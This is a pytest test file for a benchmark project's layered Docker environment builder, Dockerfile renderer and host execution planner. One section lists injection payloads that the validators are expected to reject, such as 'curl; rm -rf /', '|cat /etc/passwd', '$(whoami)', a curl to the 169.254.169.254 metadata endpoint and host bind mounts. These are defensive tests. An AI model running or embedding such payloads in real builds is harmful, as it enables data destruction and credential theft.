"""Tests for the local-first 4-layer composable environment engine and multi-OS planner."""
from __future__ import annotations

import json
import subprocess
from pathlib import Path

import pytest

from dynbench.api import (
    ComposableEnvSpec,
    ContainerBaseSpec,
    LocalImageBuilder,
    OverlaySpec,
    resolve_host_execution_plan,
)
from dynbench.cli.main import main as cli_main
from dynbench.platforms.composable_env import (
    BASE_SCHEMA,
    PACK_SCHEMA,
    list_bases,
    list_packs,
    load_base,
    load_pack,
)

ROOT = Path(__file__).resolve().parents[1]
FAKE_DIGEST = "sha256:" + "a" * 64


# ---- 1. Declarative base & pack recipe loading --------------------------------------------------------------

def test_load_all_builtin_bases_and_packs():
    bases = list_bases(ROOT)
    packs = list_packs(ROOT)

    assert {b.id for b in bases} == {"python-3.12-slim", "ubuntu-24.04", "cuda-12.4", "desktop-linux"}
    assert {p.id for p in packs} == {"media", "code", "science", "browser"}

    for base in bases:
        assert base.schema == BASE_SCHEMA
        assert base.from_image
        assert load_base(ROOT, base.id) == base

    for pack in packs:
        assert pack.schema == PACK_SCHEMA
        assert load_pack(ROOT, pack.id) == pack

    assert load_base(ROOT, "desktop-linux").target_os == "linux-desktop"
    assert "tini" in load_base(ROOT, "python-3.12-slim").apt_packages
    assert "ffmpeg" in load_pack(ROOT, "media").apt_packages
    assert "ripgrep" in load_pack(ROOT, "code").apt_packages
    assert "math-verify" in load_pack(ROOT, "science").pip_packages
    assert "playwright" in load_pack(ROOT, "browser").pip_packages


# ---- 2. Deterministic spec_hash & 4-layer Dockerfile rendering ----------------------------------------------

def test_spec_hash_determinism_and_sensitivity():
    spec_a = ComposableEnvSpec(
        base="python-3.12-slim",
        packs=("media", "code", "media"),  # duplicate pack deduped preserving order
        benchmark_overlay=OverlaySpec(name="bench-a", pip_packages=("pytest==8.3.0",)),
        task_overlay=OverlaySpec(name="task-1", env={"TASK_ID": "t1"}),
    )
    spec_b = ComposableEnvSpec(
        base="python-3.12-slim",
        packs=("media", "code"),
        benchmark_overlay=OverlaySpec(name="bench-a", pip_packages=("pytest==8.3.0",)),
        task_overlay=OverlaySpec(name="task-1", env={"TASK_ID": "t1"}),
    )
    assert spec_a.packs == ("media", "code")
    hash_a = spec_a.spec_hash(ROOT)
    assert len(hash_a) == 64
    assert hash_a == spec_b.spec_hash(ROOT)

    # Different pack order, GPU flag, or overlay must change hash
    spec_reordered = ComposableEnvSpec(base="python-3.12-slim", packs=("code", "media"))
    spec_gpu = ComposableEnvSpec(base="python-3.12-slim", packs=("media", "code"), gpus=True)
    assert spec_reordered.spec_hash(ROOT) != hash_a
    assert spec_gpu.spec_hash(ROOT) != hash_a


def test_render_dockerfile_layer_ordering_and_hygiene():
    spec = ComposableEnvSpec(
        base="ubuntu-24.04",
        packs=("code", "science"),
        benchmark_overlay=OverlaySpec(
            name="my-bench",
            apt_packages=("sqlite3",),
            pip_packages=("pydantic>=2.0",),
            env={"BENCH_MODE": "strict"},
            copy_files={"scripts/grader.py": "grader.py"},
            setup_commands=("chmod +x /workspace/grader.py",),
        ),
        task_overlay=OverlaySpec(
            name="task-42",
            pip_packages=("attrs==24.2.0",),
            env={"TASK_SEED": "42"},
            copy_files={"tasks/input.json": "inputs/input.json"},
            git_repo="https://github.com/example/repo.git",
            git_ref="deadbeef1234",
            setup_commands=("echo ready",),
        ),
    )

    df = spec.render_dockerfile(ROOT)
    assert df == spec.render_dockerfile(ROOT)  # byte-for-byte deterministic
    assert df.startswith("# syntax=docker/dockerfile:1\n")
    assert "FROM ubuntu:24.04\n" in df
    assert "DEBIAN_FRONTEND=noninteractive" in df
    assert "--no-install-recommends" in df
    assert "--mount=type=cache,target=/var/cache/apt,sharing=locked" in df
    assert "--mount=type=cache,target=/root/.cache/pip" in df
    assert 'COPY ["scripts/grader.py", "grader.py"]' in df
    assert 'COPY ["tasks/input.json", "inputs/input.json"]' in df
    assert "git clone https://github.com/example/repo.git /workspace/repo && git -C /workspace/repo checkout deadbeef1234" in df
    assert df.rstrip().endswith('ENTRYPOINT ["/usr/bin/tini", "--"]')

    # Verify strict Layer A -> Layer B (in declared order) -> Layer C -> Layer D ordering
    idx_a = df.index("# --- Layer A: Base (ubuntu-24.04) ---")
    idx_b1 = df.index("# --- Layer B: Capability Pack (code) ---")
    idx_b2 = df.index("# --- Layer B: Capability Pack (science) ---")
    idx_c = df.index("# --- Layer C: Benchmark Overlay (my-bench) ---")
    idx_d = df.index("# --- Layer D: Task Overlay (task-42) ---")
    assert idx_a < idx_b1 < idx_b2 < idx_c < idx_d


# ---- 3. Strict security validation & injection rejection ----------------------------------------------------

@pytest.mark.parametrize("bad_apt", [
    "curl; rm -rf /",
    "curl && id",
    "curl\nRUN evil",
    "UPPERCASE",
    "-flag",
    "pkg $(whoami)",
])
def test_reject_unsafe_apt_packages(bad_apt: str):
    with pytest.raises(ValueError):
        OverlaySpec(apt_packages=(bad_apt,))


@pytest.mark.parametrize("bad_pip", [
    "numpy $(id)",
    "pytest;rm -rf /",
    "scipy|cat /etc/passwd",
    "sympy && echo pwn",
    "foo`id`",
    "https://evil.test/pkg.whl --extra-index-url http://x",
    "pytest\nRUN evil",
    "-r requirements.txt",
])
def test_reject_unsafe_pip_packages(bad_pip: str):
    with pytest.raises(ValueError):
        OverlaySpec(pip_packages=(bad_pip,))


@pytest.mark.parametrize("bad_env", [
    {"lowercase": "1"},
    {"1INVALID": "1"},
    {"BAD KEY": "1"},
    {"VALID_KEY": "line1\nRUN evil"},
    {"VALID_KEY": "line1\r\nENV X=1"},
    {"VALID_KEY": "null\x00byte"},
])
def test_reject_unsafe_env_vars(bad_env: dict[str, str]):
    with pytest.raises(ValueError):
        OverlaySpec(env=bad_env)


@pytest.mark.parametrize("bad_copy", [
    {"../secret.txt": "dest.txt"},
    {"src.txt": "../escape.txt"},
    {"/etc/passwd": "passwd"},
    {"src.txt": "/etc/passwd"},
    {"a/../../b": "dest.txt"},
    {"src\nRUN evil": "dest.txt"},
    {"C:foo.txt": "dest.txt"},
    {"./foo.txt": "dest.txt"},
])
def test_reject_unsafe_copy_paths(bad_copy: dict[str, str]):
    with pytest.raises(ValueError):
        OverlaySpec(copy_files=bad_copy)


@pytest.mark.parametrize("bad_cmd", [
    "",
    "   ",
    "echo ok\nRUN evil",
    "echo ok\r\nid",
    "echo continuation \\",
    "--mount=type=bind,source=/,target=/host id",
    "  --network=host curl http://169.254.169.254/",
    "--security=insecure sh",
    "-flag",
    "cat <<EOF",
    "cat <<-EOF > /tmp/pwn",
])
def test_reject_unsafe_setup_commands(bad_cmd: str):
    with pytest.raises(ValueError):
        OverlaySpec(setup_commands=(bad_cmd,))


@pytest.mark.parametrize("bad_id", [
    "../python-3.12-slim",
    "base/sub",
    "a\\b",
    "BAD_UPPER",
    "-leading-dash",
    "",
])
def test_reject_invalid_base_and_pack_ids(bad_id: str):
    with pytest.raises(ValueError):
        ComposableEnvSpec(base=bad_id)
    with pytest.raises(ValueError):
        ComposableEnvSpec(base="python-3.12-slim", packs=(bad_id,))
    with pytest.raises(ValueError):
        load_base(ROOT, bad_id)
    with pytest.raises(ValueError):
        load_pack(ROOT, bad_id)


# ---- 4. LocalImageBuilder (mocked docker CLI) ---------------------------------------------------------------

def test_local_image_builder_cache_hit_skips_build():
    calls: list[list[str]] = []

    def fake_run(cmd, **kwargs):
        calls.append(list(cmd))
        assert cmd[:4] == ["docker", "image", "inspect", "--format={{.Id}}"]
        return subprocess.CompletedProcess(cmd, 0, stdout=FAKE_DIGEST + "\n", stderr="")

    spec = ComposableEnvSpec(base="python-3.12-slim", packs=("code",))
    builder = LocalImageBuilder(ROOT, run=fake_run)
    tag = builder.image_tag(spec)
    assert tag == f"dynbench/env:{spec.spec_hash(ROOT)[:16]}"

    image_ref = builder.ensure_built(spec)
    assert image_ref == f"dynbench/env@{FAKE_DIGEST}"
    assert len(calls) == 1  # only inspect, no docker build!

    # Digest-pinned ref plugs directly into ContainerBaseSpec
    cbs = ContainerBaseSpec(image=image_ref, network=spec.network, gpus=spec.gpus)
    assert cbs.image == image_ref


def test_local_image_builder_cache_miss_builds_with_buildkit_and_pins_digest():
    calls: list[tuple[list[str], dict | None]] = []
    inspect_count = 0
    captured_dockerfile: list[str] = []

    def fake_run(cmd, **kwargs):
        nonlocal inspect_count
        calls.append((list(cmd), kwargs.get("env")))
        if cmd[:3] == ["docker", "image", "inspect"]:
            inspect_count += 1
            if inspect_count == 1:
                return subprocess.CompletedProcess(cmd, 1, stdout="", stderr="No such image")
            return subprocess.CompletedProcess(cmd, 0, stdout=FAKE_DIGEST + "\n", stderr="")
        if cmd[:2] == ["docker", "build"]:
            df_idx = cmd.index("-f") + 1
            captured_dockerfile.append(Path(cmd[df_idx]).read_text(encoding="utf-8"))
            return subprocess.CompletedProcess(cmd, 0, stdout="Successfully built\n", stderr="")
        raise AssertionError(f"unexpected command: {cmd}")

    spec = ComposableEnvSpec(base="python-3.12-slim", packs=("media",))
    builder = LocalImageBuilder(ROOT, run=fake_run)
    cbs = builder.to_container_base_spec(spec)

    assert cbs.image == f"dynbench/env@{FAKE_DIGEST}"
    assert len(calls) == 3  # inspect (miss) -> build -> inspect (digest)
    build_cmd, build_env = calls[1]
    assert build_cmd[:4] == ["docker", "build", "-t", builder.image_tag(spec)]
    assert build_env is not None and build_env.get("DOCKER_BUILDKIT") == "1"
    assert len(captured_dockerfile) == 1
    assert captured_dockerfile[0] == spec.render_dockerfile(ROOT)


def test_local_image_builder_requires_context_dir_for_copy_files():
    def fake_run(cmd, **kwargs):
        return subprocess.CompletedProcess(cmd, 1, stdout="", stderr="not found")

    spec = ComposableEnvSpec(
        base="python-3.12-slim",
        benchmark_overlay=OverlaySpec(copy_files={"grader.py": "grader.py"}),
    )
    builder = LocalImageBuilder(ROOT, run=fake_run)
    with pytest.raises(ValueError, match="context_dir is required"):
        builder.ensure_built(spec)


# ---- 5. Unified Multi-OS Host Execution Planner -------------------------------------------------------------

def test_resolve_host_execution_plan_linux_kvm_gpu_host(monkeypatch):
    monkeypatch.delenv("DYNBENCH_MACOS_BACKEND", raising=False)
    host = dict(host_os="linux", host_arch="x86_64", has_docker=True, has_kvm=True, has_gpu=True)

    # 1. Linux CLI / Code / GPU
    p_linux = resolve_host_execution_plan(ComposableEnvSpec(base="python-3.12-slim", target_os="linux"), **host)
    assert p_linux["runnable"] is True
    assert p_linux["backend"] == "docker-local"
    assert p_linux["runtime"] == "ContainerPool"
    assert p_linux["docker_flags"] == []

    p_gpu = resolve_host_execution_plan(ComposableEnvSpec(base="cuda-12.4", target_os="linux", gpus=True), **host)
    assert p_gpu["runnable"] is True
    assert p_gpu["docker_flags"] == ["--gpus", "all"]

    # 2. Linux Desktop (lightweight Docker default + optional KVM VM)
    p_ldesktop = resolve_host_execution_plan(ComposableEnvSpec(base="desktop-linux", target_os="linux-desktop"), **host)
    assert p_ldesktop["runnable"] is True
    assert p_ldesktop["backend"] == "docker-linux-desktop"

    p_lkvm = resolve_host_execution_plan(
        ComposableEnvSpec(base="desktop-linux", target_os="linux-desktop"),
        desktop_backend="docker-kvm-linux",
        **host,
    )
    assert p_lkvm["runnable"] is True
    assert p_lkvm["backend"] == "docker-kvm-linux"
    assert "--device" in p_lkvm["docker_flags"]

    # 3. Windows Desktop (Docker-wrapped KVM)
    p_win = resolve_host_execution_plan(ComposableEnvSpec(base="ubuntu-24.04", target_os="windows-desktop"), **host)
    assert p_win["runnable"] is True
    assert p_win["backend"] == "docker-kvm-windows"
    assert p_win["user_supplied_image_required"] is True
    assert "--device" in p_win["docker_flags"]

    # 4. macOS Desktop (pluggable contract on Linux KVM)
    spec_mac = ComposableEnvSpec(base="ubuntu-24.04", target_os="macos-desktop")
    p_mac_unconfigured = resolve_host_execution_plan(spec_mac, **host)
    assert p_mac_unconfigured["runnable"] is False
    assert "DYNBENCH_MACOS_BACKEND" in p_mac_unconfigured["missing_requirements"]
    assert p_mac_unconfigured["user_supplied_image_required"] is True

    p_mac_kvm = resolve_host_execution_plan(spec_mac, desktop_backend="docker-kvm-macos", **host)
    assert p_mac_kvm["runnable"] is True
    assert p_mac_kvm["backend"] == "docker-kvm-macos"
    assert p_mac_kvm["user_supplied_image_required"] is True

    monkeypatch.setenv("DYNBENCH_MACOS_BACKEND", "remote:https://macos-worker.internal")
    p_mac_remote = resolve_host_execution_plan(spec_mac, **host)
    assert p_mac_remote["runnable"] is True
    assert p_mac_remote["backend"] == "remote-macos-runner"
    assert p_mac_remote["user_supplied_image_required"] is True


def test_resolve_host_execution_plan_host_without_kvm_or_gpu(monkeypatch):
    monkeypatch.delenv("DYNBENCH_MACOS_BACKEND", raising=False)
    host = dict(host_os="linux", host_arch="x86_64", has_docker=True, has_kvm=False, has_gpu=False)

    # Non-GPU linux and lightweight linux-desktop still work
    assert resolve_host_execution_plan(ComposableEnvSpec(base="python-3.12-slim", target_os="linux"), **host)["runnable"] is True
    assert resolve_host_execution_plan(ComposableEnvSpec(base="desktop-linux", target_os="linux-desktop"), **host)["runnable"] is True

    # GPU linux blocked
    p_gpu = resolve_host_execution_plan(ComposableEnvSpec(base="cuda-12.4", target_os="linux", gpus=True), **host)
    assert p_gpu["runnable"] is False
    assert "gpu" in p_gpu["missing_requirements"]

    # Windows KVM blocked without /dev/kvm
    p_win = resolve_host_execution_plan(ComposableEnvSpec(base="ubuntu-24.04", target_os="windows-desktop"), **host)
    assert p_win["runnable"] is False
    assert "kvm" in p_win["missing_requirements"]

    # macOS KVM blocked without /dev/kvm
    p_mac = resolve_host_execution_plan(
        ComposableEnvSpec(base="ubuntu-24.04", target_os="macos-desktop"),
        desktop_backend="docker-kvm-macos",
        **host,
    )
    assert p_mac["runnable"] is False
    assert "kvm" in p_mac["missing_requirements"]

    # Apple Silicon native Tart
    p_tart = resolve_host_execution_plan(
        ComposableEnvSpec(base="ubuntu-24.04", target_os="macos-desktop"),
        host_os="darwin",
        host_arch="arm64",
        has_docker=True,
        has_kvm=False,
        has_gpu=False,
    )
    assert p_tart["runnable"] is True
    assert p_tart["backend"] == "macos-tart"
    assert p_tart["user_supplied_image_required"] is True


# ---- 6. CLI `dynbench env compose` --------------------------------------------------------------------------

def test_cli_env_compose_list_render_and_plan(capsys):
    rc = cli_main(["env", "compose", "--list"])
    assert rc == 0
    listed = json.loads(capsys.readouterr().out)
    assert listed["schema"] == "dynbench-env-catalog/v1"
    assert {b["id"] for b in listed["bases"]} == {"python-3.12-slim", "ubuntu-24.04", "cuda-12.4", "desktop-linux"}
    assert {p["id"] for p in listed["packs"]} == {"media", "code", "science", "browser"}

    rc = cli_main([
        "env", "compose",
        "--base", "python-3.12-slim",
        "--pack", "media",
        "--pack", "code",
        "--extra-apt", "jq",
        "--extra-pip", "pydantic==2.9.2",
        "--render",
    ])
    assert rc == 0
    rendered = json.loads(capsys.readouterr().out)
    assert rendered["base"] == "python-3.12-slim"
    assert rendered["packs"] == ["media", "code"]
    assert len(rendered["spec_hash"]) == 64
    assert rendered["image_tag"] == f"dynbench/env:{rendered['spec_hash'][:16]}"
    assert "# --- Layer A: Base (python-3.12-slim) ---" in rendered["dockerfile"]
    assert "# --- Layer B: Capability Pack (media) ---" in rendered["dockerfile"]
    assert "# --- Layer B: Capability Pack (code) ---" in rendered["dockerfile"]
    assert "# --- Layer C: Benchmark Overlay (cli-extra) ---" in rendered["dockerfile"]
    assert "pydantic==2.9.2" in rendered["dockerfile"]

    rc = cli_main(["env", "compose", "--target-os", "windows-desktop", "--plan"])
    assert rc == 0
    planned = json.loads(capsys.readouterr().out)
    assert planned["plan"]["target_os"] == "windows-desktop"
    assert planned["plan"]["backend"] == "docker-kvm-windows"
    assert "dockerfile" not in planned

    # M10: --desktop-backend forwards to resolve_host_execution_plan
    rc = cli_main([
        "env", "compose",
        "--target-os", "linux-desktop",
        "--desktop-backend", "docker-kvm-linux",
        "--plan",
    ])
    assert rc == 0
    lkvm_planned = json.loads(capsys.readouterr().out)
    assert lkvm_planned["plan"]["backend"] == "docker-kvm-linux"

    rc = cli_main([
        "env", "compose",
        "--target-os", "macos-desktop",
        "--desktop-backend", "remote:https://macos-worker.internal",
        "--plan",
    ])
    assert rc == 0
    mac_planned = json.loads(capsys.readouterr().out)
    assert mac_planned["plan"]["backend"] == "remote-macos-runner"
    assert mac_planned["plan"]["runnable"] is True


# ---- 7. Regression tests for CR Audit H1, H2, H4, M5, M6, M7, L12 ------------------------------------------

def test_h4_git_repo_and_git_ref_across_layers():
    # Layer C clones into /workspace/repo; Layer D checks out ref inside /workspace/repo (not /workspace).
    spec = ComposableEnvSpec(
        base="ubuntu-24.04",
        benchmark_overlay=OverlaySpec(name="repo-layer", git_repo="https://github.com/example/project.git"),
        task_overlay=OverlaySpec(name="commit-layer", git_ref="abc123def"),
    )
    df = spec.render_dockerfile(ROOT)
    assert "RUN git clone https://github.com/example/project.git /workspace/repo" in df
    assert "RUN git -C /workspace/repo checkout abc123def" in df
    assert "git -C /workspace checkout" not in df

    # Setting git_repo on BOTH benchmark_overlay and task_overlay must fail clearly.
    with pytest.raises(ValueError, match="Only one overlay may set git_repo"):
        ComposableEnvSpec(
            base="ubuntu-24.04",
            benchmark_overlay=OverlaySpec(git_repo="https://github.com/example/a.git"),
            task_overlay=OverlaySpec(git_repo="https://github.com/example/b.git"),
        )


def test_m5_pep668_pip_and_m6_dollar_escape_and_l12_features():
    spec = ComposableEnvSpec(
        base="python-3.12-slim",
        packs=("browser",),
        benchmark_overlay=OverlaySpec(
            apt_packages=("tini=0.19.0-1",),
            pip_packages=("numpy>=1.24,<2.0", "uvicorn[standard]>=0.20,<1.0"),
            env={"GREETING": 'hello $USER "world" \\path'},
        ),
    )
    df = spec.render_dockerfile(ROOT)

    # M5: PEP 668 check without stderr suppression fallback (BuildKit cache mount enabled)
    assert "if python3 -m pip install --help 2>&1 | grep -q -- --break-system-packages;" in df
    assert "python3 -m pip install --break-system-packages" in df
    assert "2>/dev/null ||" not in df

    # M6: $ escaped inside double-quoted ENV values
    assert 'ENV GREETING="hello \\$USER \\"world\\" \\\\path"' in df

    # L12: version-pinned tini matches, multi-clause PEP 508 spec rendered, browser pack is t64-safe
    assert df.rstrip().endswith('ENTRYPOINT ["/usr/bin/tini", "--"]')
    browser_pack = load_pack(ROOT, "browser")
    assert browser_pack.apt_packages == ()
    assert "python3 -m playwright install --with-deps chromium" in browser_pack.setup_commands

    # L12: api.capabilities() advertises composable_env
    from dynbench.api import capabilities
    caps = {f["name"]: f for f in capabilities()["features"]}
    assert "composable_env" in caps
    assert caps["composable_env"]["cli"] == "env compose"


def test_h2_repo_name_validation_copy_files_isolation_symlink_and_errors(tmp_path):
    # Invalid repo_name rejected
    for bad_repo in ("-evil", "dynbench/../evil", "UPPER/env", "dynbench//env", "dynbench/", ""):
        with pytest.raises(ValueError, match="invalid repo_name"):
            LocalImageBuilder(ROOT, repo_name=bad_repo)

    # copy_files requires context_dir BEFORE inspecting cache (fake_run must not be called)
    called = {"n": 0}

    def fail_if_called(cmd, **kwargs):
        called["n"] += 1
        raise AssertionError("cache inspect should not run before context_dir validation")

    spec_copy = ComposableEnvSpec(
        base="python-3.12-slim",
        benchmark_overlay=OverlaySpec(copy_files={"grader.py": "grader.py"}),
    )
    with pytest.raises(ValueError, match="context_dir is required"):
        LocalImageBuilder(ROOT, run=fail_if_called).ensure_built(spec_copy)
    assert called["n"] == 0

    # Escaping symlink rejected
    outside = tmp_path / "outside_secret.txt"
    outside.write_text("TOP_SECRET", encoding="utf-8")
    ctx = tmp_path / "ctx"
    ctx.mkdir()
    (ctx / "grader.py").symlink_to(outside)
    with pytest.raises(ValueError, match="escapes context_dir"):
        LocalImageBuilder(ROOT, run=fail_if_called).ensure_built(spec_copy, context_dir=ctx)
    assert called["n"] == 0

    # Replace symlink with real file + add unrelated secret file in ctx
    (ctx / "grader.py").unlink()
    (ctx / "grader.py").write_text("print('v1')\n", encoding="utf-8")
    (ctx / "secrets.env").write_text("API_KEY=do_not_ship\n", encoding="utf-8")

    staged_snapshots: list[set[str]] = []
    built_tags: list[str] = []

    def fake_docker(cmd, **kwargs):
        if cmd[:3] == ["docker", "image", "inspect"]:
            tag = cmd[-1]
            if tag in built_tags:
                return subprocess.CompletedProcess(cmd, 0, stdout=FAKE_DIGEST + "\n", stderr="")
            return subprocess.CompletedProcess(cmd, 1, stdout="", stderr="No such image")
        if cmd[:2] == ["docker", "build"]:
            build_ctx = Path(cmd[-1])
            staged_snapshots.append({p.relative_to(build_ctx).as_posix() for p in build_ctx.rglob("*") if p.is_file()})
            built_tags.append(cmd[cmd.index("-t") + 1])
            return subprocess.CompletedProcess(cmd, 0, stdout="ok\n", stderr="")
        raise AssertionError(f"unexpected cmd: {cmd}")

    builder = LocalImageBuilder(ROOT, run=fake_docker)
    tag_v1 = builder.image_tag(spec_copy, context_dir=ctx)
    ref_v1 = builder.ensure_built(spec_copy, context_dir=ctx)
    assert ref_v1 == f"dynbench/env@{FAKE_DIGEST}"
    assert built_tags == [tag_v1]
    # Only declared grader.py staged inside isolated ctx/; Dockerfile sits outside and secrets.env NEVER shipped!
    assert staged_snapshots == [{"grader.py"}]

    # Modifying grader.py content MUST change tag and trigger a fresh build
    (ctx / "grader.py").write_text("print('v2')\n", encoding="utf-8")
    tag_v2 = builder.image_tag(spec_copy, context_dir=ctx)
    assert tag_v2 != tag_v1
    builder.ensure_built(spec_copy, context_dir=ctx)
    assert built_tags == [tag_v1, tag_v2]

    # OSError / TimeoutExpired wrapped cleanly
    def raise_oserror(cmd, **kwargs):
        raise FileNotFoundError("docker not found")

    def raise_timeout(cmd, **kwargs):
        raise subprocess.TimeoutExpired(cmd, 30)

    spec_plain = ComposableEnvSpec(base="python-3.12-slim")
    b_err = LocalImageBuilder(ROOT, run=raise_oserror)
    assert b_err._inspect_image_id("dynbench/env:deadbeef") is None
    with pytest.raises(RuntimeError, match="local docker build error"):
        b_err.ensure_built(spec_plain)

    b_to = LocalImageBuilder(ROOT, run=raise_timeout)
    assert b_to._inspect_image_id("dynbench/env:deadbeef") is None
    with pytest.raises(RuntimeError, match="local docker build error"):
        b_to.ensure_built(spec_plain)


def test_m7_host_execution_plan_edge_cases(monkeypatch):
    monkeypatch.delenv("DYNBENCH_MACOS_BACKEND", raising=False)

    # Explicit host_os different from local defaults omitted capabilities conservatively to False
    other_os = "windows" if resolve_host_execution_plan(ComposableEnvSpec(base="python-3.12-slim"))["host"]["os"] != "windows" else "linux"
    p_other = resolve_host_execution_plan(ComposableEnvSpec(base="python-3.12-slim"), host_os=other_os)
    assert p_other["host"]["docker"] is False
    assert p_other["host"]["kvm"] is False
    assert p_other["host"]["gpu"] is False

    # linux-desktop: unknown backend rejected; docker-linux accepted; docker-kvm-linux checks spec.gpus
    host_no_gpu = dict(host_os="linux", host_arch="x86_64", has_docker=True, has_kvm=True, has_gpu=False)
    p_ld_ok = resolve_host_execution_plan(
        ComposableEnvSpec(base="desktop-linux", target_os="linux-desktop"),
        desktop_backend="docker-linux",
        **host_no_gpu,
    )
    assert p_ld_ok["runnable"] is True
    assert p_ld_ok["backend"] == "docker-linux-desktop"

    p_ld_bad = resolve_host_execution_plan(
        ComposableEnvSpec(base="desktop-linux", target_os="linux-desktop"),
        desktop_backend="bogus-backend",
        **host_no_gpu,
    )
    assert p_ld_bad["runnable"] is False
    assert "unsupported desktop_backend" in p_ld_bad["reason"]

    p_ld_kvm_gpu = resolve_host_execution_plan(
        ComposableEnvSpec(base="desktop-linux", target_os="linux-desktop", gpus=True),
        desktop_backend="docker-kvm-linux",
        **host_no_gpu,
    )
    assert p_ld_kvm_gpu["runnable"] is False
    assert "gpu" in p_ld_kvm_gpu["missing_requirements"]
    assert "--gpus" in p_ld_kvm_gpu["docker_flags"]

    # macos-desktop: empty remote URLs and unrecognized desktop_backend rejected explicitly
    spec_mac = ComposableEnvSpec(base="ubuntu-24.04", target_os="macos-desktop")
    host_linux_x64 = dict(host_os="linux", host_arch="x86_64", has_docker=True, has_kvm=True, has_gpu=False)
    for bad_backend in ("remote:", "http://", "https://", "ssh://", "remote:https://", "totally-unknown"):
        p_bad = resolve_host_execution_plan(spec_mac, desktop_backend=bad_backend, **host_linux_x64)
        assert p_bad["runnable"] is False, bad_backend
        assert "unsupported desktop_backend" in p_bad["reason"], bad_backend
        assert "DYNBENCH_MACOS_BACKEND" not in p_bad["missing_requirements"], bad_backend

    # macos-desktop: docker-kvm-macos on Linux ARM64 requires x86_64
    p_mac_arm64 = resolve_host_execution_plan(
        spec_mac,
        desktop_backend="docker-kvm-macos",
        host_os="linux",
        host_arch="arm64",
        has_docker=True,
        has_kvm=True,
        has_gpu=False,
    )
    assert p_mac_arm64["runnable"] is False
    assert "x86_64" in p_mac_arm64["missing_requirements"]
